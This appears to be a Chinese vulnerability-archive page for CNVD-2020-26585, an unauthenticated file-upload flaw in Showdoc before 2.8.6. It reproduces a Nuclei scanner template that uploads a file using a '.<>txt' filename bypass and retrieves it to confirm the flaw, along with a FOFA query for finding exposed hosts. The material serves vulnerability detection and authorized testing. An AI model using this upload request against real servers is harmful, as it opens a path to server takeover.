---
title: 'CNVD-2020-26585: Showdoc <2.8.6 - File Uploads'
cve: ''
severity: 高危
type: ''
vendor: star7th
product: Showdoc
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-26585.yaml
biupoc_url: https://poc.biu.life/ti/-AhBdbPnhPgHCuPUoZ7xD-X-sypK0zcUo6yrVtmXsRd5uHI1-3kWcksO2X0wGL7G1Svnto1s5dkvy1lehrDJ8MdhZdpLtQ
references:
- https://nvd.nist.gov/vuln/detail/CVE-2025-0520
- https://github.com/vulhub/vulhub/tree/master/showdoc/CNVD-2020-26585
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-26585
- https://www.vulncheck.com/advisories/showdoc-unauthenticated-file-upload-rce
- https://thehackernews.com/2026/04/showdoc-rce-flaw-cve-2025-0520-actively.html
- https://github.com/advisories/GHSA-6jmr-r7p6-f5wr
- https://hackread.com/showdoc-vulnerability-patch-2020-server-takeover/
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ShowDoc%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%20CNVD-2020-26585.md
---

# CNVD-2020-26585: Showdoc <2.8.6 - File Uploads

> 数据来源：[BiuPoC](https://poc.biu.life/ti/-AhBdbPnhPgHCuPUoZ7xD-X-sypK0zcUo6yrVtmXsRd5uHI1-3kWcksO2X0wGL7G1Svnto1s5dkvy1lehrDJ8MdhZdpLtQ) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Showdoc
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

ShowDoc is an online API and technical documentation tool that is very suitable for IT teams. Showdoc has a file upload vulnerability, which attackers can exploit to gain server permissions.

## PoC

```yaml
id: CNVD-2020-26585

info:
  name: Showdoc <2.8.6 - File Uploads
  author: pikpikcu,Co5mos
  severity: critical
  description: |
    ShowDoc is an online API and technical documentation tool that is very suitable for IT teams. Showdoc has a file upload vulnerability, which attackers can exploit to gain server permissions.
  reference:
    - https://vul.wangan.com/a/CNVD-2020-26585
    - https://blog.csdn.net/qq_48985780/article/details/122211136
    - https://github.com/star7th/showdoc/pull/1059
  classification:
    cvss-metrics: CVSS:3.0/AV:N/AC:L/PR:N/UI:N/S:C/C:H/I:L/A:L
    cvss-score: 9.9
    cwe-id: CWE-434
  metadata:
    verified: true
    max-request: 2
    fofa-query: app="ShowDoc"
  tags: cnvd,cnvd2020,showdoc,fileupload,intrusive,vuln
variables:
  str1: "{{randstr}}"

http:
  - raw:
      - |
        POST /index.php?s=/home/page/uploadImg HTTP/1.1
        Host: {{Hostname}}
        Content-Type: multipart/form-data; boundary=--------------------------835846770881083140190633

        ----------------------------835846770881083140190633
        Content-Disposition: form-data; name="editormd-image-file"; filename="{{randstr}}.<>txt"
        Content-Type: text/plain

        {{str1}}
        ----------------------------835846770881083140190633--
      - |
        GET /Public//Uploads//{{date}}//{{file}} HTTP/1.1
        Host: {{Hostname}}

    matchers:
      - type: dsl
        dsl:
          - status_code_2 == 200
          - body_2 == str1
        condition: and

    extractors:
      - type: regex
        name: date
        part: body
        group: 1
        regex:
          - '(\d{4}-\d{2}-\d{2})\\/([a-f0-9]+\.txt)'
        internal: true

      - type: regex
        name: file
        part: body
        group: 2
        regex:
          - '(\d{4}-\d{2}-\d{2})\\/([a-f0-9]+\.txt)'
        internal: true
# digest: 4b0a00483046022100d96187e451d184367c6bbd2e34f0d1b9fe3438a0186dc96d866947a11571751f022100ded6be77b68d2aedd657fe4cd12e684c1954a8afeaab0f4c34a9e1cf204d0943:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_cnvd-2020-26585-showdoc-2-8-6-file-uploads.yaml`](../../pocs/2025/2025_cnvd-2020-26585-showdoc-2-8-6-file-uploads.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cnvd/2020/CNVD-2020-26585.yaml
- https://nvd.nist.gov/vuln/detail/CVE-2025-0520
- https://github.com/vulhub/vulhub/tree/master/showdoc/CNVD-2020-26585
- https://www.cnvd.org.cn/flaw/show/CNVD-2020-26585
- https://www.vulncheck.com/advisories/showdoc-unauthenticated-file-upload-rce
- https://thehackernews.com/2026/04/showdoc-rce-flaw-cve-2025-0520-actively.html
- https://github.com/advisories/GHSA-6jmr-r7p6-f5wr
- https://hackread.com/showdoc-vulnerability-patch-2020-server-takeover/
- https://github.com/Threekiii/Awesome-POC/blob/master/Web%E5%BA%94%E7%94%A8%E6%BC%8F%E6%B4%9E/ShowDoc%20%E5%89%8D%E5%8F%B0%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%20CNVD-2020-26585.md
